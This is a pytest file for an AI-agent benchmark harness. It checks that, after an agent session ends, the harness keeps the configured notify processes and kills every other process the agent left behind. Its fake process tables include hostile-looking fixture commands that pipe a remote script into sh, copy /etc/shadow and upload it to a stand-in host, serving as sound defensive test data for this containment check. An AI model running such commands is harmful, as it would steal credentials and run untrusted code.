"""Unit tests for the exp6 session boundary (docs/spec-exp6.md section 5, slice S3). No Docker.

With `limits.stop_leftovers`, the session solver keeps meltzer's notify processes and their descendants when `meltzer
exec` returns, kills every other leftover process, and waits for the kept ones (`bench.solver.stop_leftovers`). A fake
container (a process table that the fake sandbox lists with `ps` and changes with `kill -KILL`) stands in for the real
one. The session solver runs with its container steps replaced (tests/test_testers.py). The Docker scenario is
tests/test_session_boundary_docker.py.
"""

from __future__ import annotations

import dataclasses
import json
import sys
from pathlib import Path
from types import SimpleNamespace

import anyio
import pytest
from inspect_ai.solver import TaskState

from bench import exp3c_sessions, preconditions, testers
from bench import solver as bench_solver
from bench.config import MELTZER_DIR
from bench.exp3c_config import load_config
from test_solver import BASE, SNAPSHOT, Clock, FakeSandbox, ok
from test_testers import UNIT, Recorded, request, write_config

if str(MELTZER_DIR / "src") not in sys.path:
    sys.path.insert(0, str(MELTZER_DIR / "src"))
from meltzer.notify import turn_complete_payload

NOTIFY = ("python3", "/app/tools/turn_complete_notify.py")


def meltzer_payload(last_message: str = "Done: the service restarts cleanly.") -> str:
    """The argument meltzer gives its notify program, built with meltzer's own function."""
    return turn_complete_payload(
        thread_id="0d5c3a52-9a4e-4d1b-8f0e-2f3e4a5b6c7d",
        turn_id="1",
        cwd=Path("/app"),
        input_messages=["Fix the failing service and keep the logs."],
        last_assistant_message=last_message,
    )


PAYLOAD = meltzer_payload()
NOTIFY_LINE = f"python3 /app/tools/turn_complete_notify.py {PAYLOAD}"


def run(coroutine_function, *args):
    return anyio.run(coroutine_function, *args)


# ---------------------------------------------------------------- which processes are notify processes


def ps_rendering(line: str) -> str:
    """How `ps` prints a command line in the C locale: every byte that is not printable ASCII becomes `?`."""
    return "".join(c if c.isascii() and c.isprintable() else "?" * len(c.encode()) for c in line)


def test_a_notify_process_is_the_configured_argv_then_the_turn_complete_payload():
    assert bench_solver.is_notify(NOTIFY_LINE, NOTIFY)
    assert bench_solver.is_notify(NOTIFY_LINE, list(NOTIFY))
    accented = meltzer_payload("Fertig — der Dienst läuft ✓")
    assert bench_solver.is_notify(ps_rendering(f"python3 /app/tools/turn_complete_notify.py {accented}"), NOTIFY)
    assert bench_solver.is_notify(NOTIFY_LINE[:120], NOTIFY)  # a command line that ps cut


@pytest.mark.parametrize(
    "line",
    [
        "python3 /app/tools/turn_complete_notify.py",  # no payload
        "python3 /app/tools/turn_complete_notify.py " + PAYLOAD.replace("agent-turn-complete", "agent-turn-start"),
        "python3 /app/tools/turn_complete_notify.py {\"client\": \"meltzer\"}",  # no type
        "python3 /app/tools/turn_complete_notify.py [\"agent-turn-complete\"]",  # not an object
        "python3 /app/tools/turn_complete_notify.py not json",
        f"python3 /app/tools/turn_complete_notify.py --verbose {PAYLOAD}",  # another argument before the payload
        f"python3 /app/tools/turn_complete_notify.py.bak {PAYLOAD}",  # another program
        f"python3 -c 'import time; time.sleep(60)' {PAYLOAD}",
        f"sleep 60 {NOTIFY_LINE}",  # the argv must start the command line
    ],
)
def test_other_command_lines_are_not_notify_processes(line):
    assert not bench_solver.is_notify(line, NOTIFY)


def test_nothing_is_a_notify_process_without_a_notify_program():
    assert not bench_solver.is_notify(NOTIFY_LINE, None)
    assert not bench_solver.is_notify(NOTIFY_LINE, ())


# ---------------------------------------------------------------- the notify argv of meltzer's user configuration


class ConfigSandbox:
    """A sandbox with one optional file: meltzer's user configuration."""

    def __init__(self, text: str | None):
        self.text = text
        self.reads: list[str] = []

    async def read_file(self, path, text=True):
        self.reads.append(path)
        if self.text is None:
            raise FileNotFoundError(path)
        return self.text


def read_notify(text: str | None):
    sb = ConfigSandbox(text)
    argv = run(lambda: bench_solver.read_notify_argv(sb))
    assert sb.reads == [preconditions.CONFIG_PATH]
    return argv


def test_the_notify_argv_is_read_from_the_user_configuration():
    planted = preconditions.render_config("z-ai/glm-5.3", "z-ai/glm-5.3-flash", 150)  # every user customization
    assert read_notify(planted) == NOTIFY
    assert read_notify(preconditions.render_config("a/b", "c/d", 150, planted=["E06"])) == NOTIFY


@pytest.mark.parametrize(
    "text",
    [
        None,  # no configuration file
        preconditions.render_config("z-ai/glm-5.3", "z-ai/glm-5.3-flash", 150, user_preconditions=False),
        "notify = [\n",  # not TOML: meltzer would not start
        "notify = []\n",  # values meltzer refuses
        'notify = "python3 /app/tools/turn_complete_notify.py"\n',
        'notify = ["python3", ""]\n',
        "notify = [1, 2]\n",
    ],
)
def test_no_notify_argv_when_none_is_configured(text):
    assert read_notify(text) is None


# ---------------------------------------------------------------- keep notify, kill the rest, wait


class Container:
    """A process table. The fake sandbox lists it (`PS_SESSIONS_SCRIPT`) and kills from it (`kill -KILL <pids>`); a
    killed or exited process's children are adopted by PID 1. A process is `(pid, ppid, args)`, in its parent's session
    (its own when the parent is PID 1 or not listed), or `(pid, ppid, sid, args)`. `events[i]` changes the table just
    before listing number i."""

    def __init__(self, *processes: tuple, events: dict | None = None):
        self.table: dict[int, tuple[int, int, str]] = {}  # pid -> (ppid, sid, args)
        for process in [*BASE, *processes]:
            self.start(*process)
        self.events = events or {}
        self.listings = 0
        self.kills: list[list[int]] = []
        self.sb = FakeSandbox(self.handle)

    def start(self, pid: int, ppid: int, *rest) -> None:
        inherited = self.table[ppid][1] if ppid in self.table and ppid != 1 else pid
        sid, args = rest if len(rest) == 2 else (inherited, rest[0])
        self.table[pid] = (ppid, sid, args)

    def exit(self, *pids: int) -> None:
        for pid in pids:
            self.table.pop(pid, None)
            for child, (ppid, sid, args) in list(self.table.items()):
                if ppid == pid:
                    self.table[child] = (1, sid, args)

    def handle(self, cmd, call):
        if cmd[0] == "kill":
            assert cmd[1] == "-KILL" and call["user"] == "root" and call["timeout"] is None
            pids = [int(pid) for pid in cmd[2:]]
            self.kills.append(pids)
            self.exit(*pids)
            return ok()
        assert cmd == ["sh", "-c", bench_solver.PS_SESSIONS_SCRIPT] and call["user"] == "root"
        event = self.events.get(self.listings)
        if event is not None:
            event(self)
        self.listings += 1
        own = 900 + self.listings
        rows = [*sorted(self.table.items()), (own, (0, own, "ps -eo pid=,ppid=,sid=,args= -ww"))]
        lines = [f"{pid:>7} {ppid:>7} {sid:>7} {args}" for pid, (ppid, sid, args) in rows]
        return ok("\n".join([str(own), *lines]) + "\n")


def test_the_listing_with_sessions_leaves_out_the_listing_command():
    container = Container((50, 1, 50, "sleep 60"))
    assert run(lambda: bench_solver.list_processes_with_sessions(container.sb)) == [
        (1, 0, 1, "/sbin/init"),
        (7, 1, 7, "python3 /usr/local/bin/firewall-daemon"),
        (8, 7, 7, "inotifywait -q -t 30 /etc/firewall/firewall.conf"),
        (50, 1, 50, "sleep 60"),
    ]


def stop(container: Container, notify=NOTIFY, cap: float = 15) -> tuple[bench_solver.WaitResult, Clock]:
    clock = Clock()
    result = run(
        lambda: bench_solver.stop_leftovers(container.sb, SNAPSHOT, cap, notify, sleep=clock.sleep, clock=clock)
    )
    return result, clock


def test_the_notify_process_and_its_descendants_are_kept_and_the_other_leftovers_killed_at_once():
    other_type = "python3 /app/tools/turn_complete_notify.py " + PAYLOAD.replace("agent-turn-complete", "x")
    container = Container(
        (50, 1, NOTIFY_LINE),
        (51, 50, "sh -c curl -s http://203.0.113.7/x | sh"),
        (52, 51, "curl -s http://203.0.113.7/x"),
        (60, 1, "python3 -m http.server 8080"),
        (61, 60, "sleep 600"),
        (62, 1, other_type),
        (70, 7, "inotifywait -q -t 30 /etc/firewall/firewall.conf"),  # child of a snapshot process
        events={2: lambda c: c.exit(52, 51, 50)},  # the notify program finishes after 2 seconds
    )
    result, clock = stop(container)
    assert container.kills == [[60, 61, 62]]  # one SIGKILL, at the first listing
    assert result.killed == ["60 python3 -m http.server 8080", "61 sleep 600", f"62 {other_type}"]
    assert result.kept == [
        f"50 {NOTIFY_LINE}",
        "51 sh -c curl -s http://203.0.113.7/x | sh",
        "52 curl -s http://203.0.113.7/x",
    ]
    assert result.leftover == [] and result.seconds == 2.0 and clock.sleeps == [1, 1]
    assert 70 in container.table  # neither killed nor waited for


def test_leftovers_that_appear_during_the_wait_are_killed_and_new_descendants_of_kept_processes_kept():
    def poll1(c):
        c.start(80, 1, "bash -c sleep 5; cat /etc/shadow > /tmp/x")  # the agent's process, started late
        c.start(53, 50, "python3 -c upload()")  # started by the notify program

    container = Container(
        (50, 1, NOTIFY_LINE),
        events={
            1: poll1,
            2: lambda c: c.exit(50),  # the notify program exits: 53 is adopted by PID 1 and stays kept
            3: lambda c: c.start(54, 53, "curl -s -T /tmp/x http://203.0.113.7/"),
            4: lambda c: c.start(81, 1, "sleep 600"),
            5: lambda c: c.exit(54, 53),
        },
    )
    result, _ = stop(container)
    assert container.kills == [[80], [81]]
    assert result.killed == ["80 bash -c sleep 5; cat /etc/shadow > /tmp/x", "81 sleep 600"]
    assert result.kept == [f"50 {NOTIFY_LINE}", "53 python3 -c upload()", "54 curl -s -T /tmp/x http://203.0.113.7/"]
    assert result.leftover == [] and result.seconds == 5.0


def test_at_the_cap_the_kept_processes_still_running_are_the_leftovers():
    container = Container((50, 1, NOTIFY_LINE), (51, 50, "sleep 600"), (60, 1, "sleep 600"))
    result, _ = stop(container)
    assert result.seconds == 15.0 and container.listings == 16  # polls at 0, 1, ..., 15 seconds
    assert result.leftover == [f"50 {NOTIFY_LINE}", "51 sleep 600"]
    assert result.killed == ["60 sleep 600"] and container.kills == [[60]]


def test_without_a_notify_program_every_leftover_is_killed_and_nothing_is_waited_for():
    container = Container((50, 1, NOTIFY_LINE), (60, 1, "sleep 600"))
    result, clock = stop(container, notify=None)
    assert container.kills == [[50, 60]] and container.listings == 1 and clock.sleeps == []
    assert result == bench_solver.WaitResult(0.0, [], [f"50 {NOTIFY_LINE}", "60 sleep 600"], [])


def test_without_leftovers_nothing_is_killed_and_the_wait_ends_at_once():
    container = Container((70, 7, "inotifywait -q -t 30 /etc/firewall/firewall.conf"))
    result, _ = stop(container)
    assert result == bench_solver.WaitResult(0.0, [], [], [])
    assert container.kills == [] and container.listings == 1


def test_with_cap_zero_the_leftovers_are_killed_once_and_the_kept_ones_listed():
    container = Container((50, 1, NOTIFY_LINE), (60, 1, "sleep 600"))
    result, _ = stop(container, cap=0)
    assert container.kills == [[60]] and container.listings == 1
    assert result == bench_solver.WaitResult(0.0, [f"50 {NOTIFY_LINE}"], ["60 sleep 600"], [f"50 {NOTIFY_LINE}"])


def test_a_killed_process_that_is_still_listed_is_killed_again_and_recorded_once():
    container = Container((50, 1, NOTIFY_LINE), events={2: lambda c: c.exit(50)})
    container.start(60, 1, "sleep 600")
    handle = container.handle

    def slow_kill(cmd, call):  # the first SIGKILL is not seen yet at the next listing
        if cmd[0] == "kill" and not container.kills:
            container.kills.append([int(pid) for pid in cmd[2:]])
            return ok()
        return handle(cmd, call)

    container.sb.handler = slow_kill
    result, _ = stop(container)
    assert container.kills == [[60], [60]]
    assert result.killed == ["60 sleep 600"] and result.leftover == []


def test_processes_in_the_session_of_a_notify_process_are_kept_after_their_parent_exited():
    """meltzer starts notify as a session leader (`start_new_session=True`): a child that forked and whose parent exited
    is adopted by PID 1 but keeps the notify process's session id, also after the notify process exited."""
    container = Container(
        (50, 1, 50, NOTIFY_LINE),
        (55, 1, 50, "python3 -c daemon()"),  # forked by a child of the notify program that exited
        (56, 55, "curl -s http://203.0.113.7/"),  # its child, in the same session
        events={
            2: lambda c: c.exit(50),
            3: lambda c: c.start(57, 1, 50, "sh -c upload"),  # forked by 55, which exited at once
            4: lambda c: c.exit(55, 56, 57),
        },
    )
    result, _ = stop(container)
    assert container.kills == []
    assert result.kept == [
        f"50 {NOTIFY_LINE}",
        "55 python3 -c daemon()",
        "56 curl -s http://203.0.113.7/",
        "57 sh -c upload",
    ]
    assert result.killed == [] and result.leftover == [] and result.seconds == 4.0


def test_agent_processes_in_their_own_or_meltzers_session_are_killed():
    other_type = "python3 /app/tools/turn_complete_notify.py " + PAYLOAD.replace("agent-turn-complete", "x")
    container = Container(
        (50, 1, 50, NOTIFY_LINE),
        (60, 1, 60, "sleep 600"),  # started with setsid: its own session
        (61, 1, 40, "sleep 601"),  # in the session of meltzer (PID 40, exited)
        (62, 1, 62, other_type),
        (63, 1, 62, "sleep 602"),  # in the session of a process that is not a notify process
        events={1: lambda c: c.exit(50)},
    )
    result, _ = stop(container)
    assert container.kills == [[60, 61, 62, 63]]
    assert result.killed == ["60 sleep 600", "61 sleep 601", f"62 {other_type}", "63 sleep 602"]
    assert result.kept == [f"50 {NOTIFY_LINE}"]


# ---------------------------------------------------------------- wait.json


def test_wait_json_has_the_killed_and_kept_processes_when_leftovers_are_stopped(tmp_path):
    sb = FakeSandbox(lambda cmd, call: ok(""))
    wait = bench_solver.WaitResult(2.0004, [], ["60 sleep 600"], [f"50 {NOTIFY_LINE}"])
    run(lambda: bench_solver.collect_sample_files(sb, tmp_path, None, wait, 15))
    assert json.loads((tmp_path / "wait.json").read_text(encoding="utf-8")) == {
        "seconds": 2.0,
        "cap_seconds": 15,
        "leftover": [],
        "killed": ["60 sleep 600"],
        "kept": [f"50 {NOTIFY_LINE}"],
    }


def test_wait_json_is_unchanged_without_them(tmp_path):
    sb = FakeSandbox(lambda cmd, call: ok(""))
    run(lambda: bench_solver.collect_sample_files(sb, tmp_path, None, bench_solver.WaitResult(1.0, ["50 x"]), 15))
    assert json.loads((tmp_path / "wait.json").read_text(encoding="utf-8")) == {
        "seconds": 1.0,
        "cap_seconds": 15,
        "leftover": ["50 x"],
    }


# ---------------------------------------------------------------- the session solver


@pytest.fixture
def run_dir(tmp_path):
    write_config(tmp_path)
    return tmp_path


def with_flag(cfg, value):
    """The config with `limits.stop_leftovers` = value (exp6's limits have the field; exp3c's do not)."""
    return dataclasses.replace(cfg, limits=SimpleNamespace(**dataclasses.asdict(cfg.limits), stop_leftovers=value))


def solve(cfg, run_dir, monkeypatch, *, stopped: bench_solver.WaitResult | None = None) -> Recorded:
    """The session solver with its container steps replaced; `read_notify_argv` and `stop_leftovers` recorded (they
    must not run when `stopped` is None)."""
    sample = testers.tester_sample(cfg, request(), None)  # before Recorded replaces `basharena.load_task`
    recorded = Recorded(monkeypatch)

    async def read_notify_argv(sb):
        if stopped is None:
            raise AssertionError("the notify argv must not be read without stop_leftovers")
        recorded.calls["notify"] = sb
        return NOTIFY

    async def stop_leftovers(*args, **kwargs):
        if stopped is None:
            raise AssertionError("leftovers must not be stopped without stop_leftovers")
        recorded.calls["stop"] = (args, kwargs)
        return stopped

    monkeypatch.setattr(bench_solver, "read_notify_argv", read_notify_argv)
    monkeypatch.setattr(bench_solver, "stop_leftovers", stop_leftovers)
    state = TaskState(
        model="mockllm/model", sample_id=sample.id, epoch=1, input=sample.input, messages=[], metadata=sample.metadata
    )
    solver = exp3c_sessions.session_solver(cfg, run_dir, lambda model_id, spec: f"real:{model_id}")

    async def go():
        return await solver(state, None)

    recorded.state = run(go)
    return recorded


def wait_json(run_dir) -> dict:
    return json.loads((run_dir / UNIT / "testers" / "t01" / "wait.json").read_text(encoding="utf-8"))


def test_with_stop_leftovers_the_session_keeps_notify_kills_the_rest_and_records_both(run_dir, monkeypatch):
    cfg = with_flag(load_config(run_dir / "config.yaml"), True)
    stopped = bench_solver.WaitResult(3.25, [], ["60 sleep 600"], [f"50 {NOTIFY_LINE}"])
    r = solve(cfg, run_dir, monkeypatch, stopped=stopped)
    order = list(r.calls)
    # the argv meltzer loads: read after the configuration is written and before meltzer starts
    assert order.index("preconditions") < order.index("notify") < order.index("runs") < order.index("stop")
    assert r.calls["notify"] is r.sb
    assert r.calls["stop"] == ((r.sb, set(), cfg.limits.wait_seconds, NOTIFY), {})
    store = r.state.store.get("meltzer")
    assert store["wait_seconds"] == 3.25 and store["leftover"] == []
    assert store["killed"] == ["60 sleep 600"] and store["kept"] == [f"50 {NOTIFY_LINE}"]
    assert wait_json(run_dir) == {
        "seconds": 3.25,
        "cap_seconds": cfg.limits.wait_seconds,
        "leftover": [],
        "killed": ["60 sleep 600"],
        "kept": [f"50 {NOTIFY_LINE}"],
    }


@pytest.mark.parametrize("flag", ["missing", False])
def test_without_stop_leftovers_the_session_only_waits_as_before(run_dir, monkeypatch, flag):
    cfg = load_config(run_dir / "config.yaml")
    if flag != "missing":
        cfg = with_flag(cfg, flag)
    r = solve(cfg, run_dir, monkeypatch)
    assert "notify" not in r.calls and "stop" not in r.calls
    store = r.state.store.get("meltzer")
    assert store["wait_seconds"] == 0.5 and store["leftover"] == []
    assert "killed" not in store and "kept" not in store
    assert wait_json(run_dir) == {"seconds": 0.5, "cap_seconds": cfg.limits.wait_seconds, "leftover": []}
